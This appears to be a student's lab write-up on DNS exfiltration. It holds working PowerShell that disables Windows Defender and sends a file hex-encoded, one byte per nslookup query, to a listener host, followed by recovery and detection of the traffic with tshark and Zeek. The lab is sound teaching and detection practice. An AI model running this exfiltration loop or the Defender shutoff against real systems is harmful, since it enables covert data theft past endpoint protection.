# Lab 11: The Raven Flies

in this lab we are going to exfil a secret file off DC01 as hex over DNS to kali, then rebuild it and hunt it with tshark and zeek.

## Capture Setup

first we are going to get kali ready to catch the traffic.

1. make a working folder with `mkdir ~/exfil` then `cd ~/exfil`
2. install tshark with `sudo apt update && sudo apt install -y tshark` and pick No on the non-superuser capture prompt
3. start the capture with `sudo tcpdump -i eth0 -w exfil.pcap` and leave it running

## Secret File

now we are going to make the fake classified file on DC01. open PowerShell as admin, turn off defender with `Set-MpPreference -DisableRealtimeMonitoring $true`, then run:

```powershell
Set-Content -Path "C:\Users\Public\secret.txt" -Value @"
THIS IS CLASSIFIED DATA
IF YOU DO NOT KNOW WHAT YOU ARE DOING? CLOSE THE DOCUMENT
This document explains how to create the best recipes :)
"@
```

## Hex Conversion

next we are going to turn the file into hex, one byte per line.

```powershell
Get-Content "C:\Users\Public\secret.txt" | ForEach-Object {
[System.Text.Encoding]::UTF8.GetBytes($_) | ForEach-Object { "{0:x2}" -f $_ }
} > C:\Users\Public\secret.hex
```

- check it with `(Get-Content C:\Users\Public\secret.hex).Count`, it should come back 136
- `(Get-Content C:\Users\Public\secret.hex) -join ' '` shows the whole thing on one screen

## DNS Exfil

now we are going to send each hex line out as a subdomain lookup to kali at 10.2.10.114.

```powershell
foreach ($line in Get-Content "C:\Users\Public\secret.hex") {
nslookup "$line.remotesrv.lab" 10.2.10.114
}
```

- let it run until the last lookup (`29.remotesrv.lab`) finishes
- once this is done stop tcpdump on kali with `Ctrl+C`

## tshark Extraction

now we are going to pull the DNS names back out of the pcap on kali.

1. dump every query name with `tshark -r exfil.pcap -Y "dns.qry.name" -T fields -e dns.qry.name`
2. pull just the exfil labels into a file with `tshark -r exfil.pcap -Y "dns.qry.name contains remotesrv.lab" -T fields -e dns.qry.name | cut -d"." -f1 | uniq > recovered.hex`

## Rebuilding the File

next we are going to turn the hex back into text.

1. `xxd -r -p recovered.hex recovered.txt`
2. `cat recovered.txt` to read the message

## Zeek Analysis

now we are going to run the pcap through zeek on the ubuntu box.

1. on ubuntu make a folder with `mkdir ~/exfil`
2. from kali copy the pcap over with `scp ~/exfil/exfil.pcap champuser@10.2.10.174:~/exfil/`
3. on ubuntu `cd ~/exfil` and run `zeek -C -r exfil.pcap`
4. look at the exfil queries with `cat dns.log | grep remotesrv.lab`
5. count queries by name with `cat dns.log | awk '{print $10}' | sort | uniq -c | sort -nr`

## Reflection

this lab went pretty smooth and was a good one to end the semester on. tshark wasn't on kali so i had to apt install it before the extraction. the main thing that broke was i stopped the exfil loop partway through the first time and reran it while tcpdump was still going, so the first 26 bytes landed in the pcap twice and the rebuilt message starts with "THIS IS CLASIFIED DATAIF Y" before the full message. uniq also merges real repeated bytes, so CLASSIFIED comes back with one S. on the hunting side zeek made it really obvious, one host sending 160+ lookups for hex subdomains under one domain straight to a workstation IP and never getting an answer.

Done!!!

formatting and creation of this tech doc was made with the assistance of AI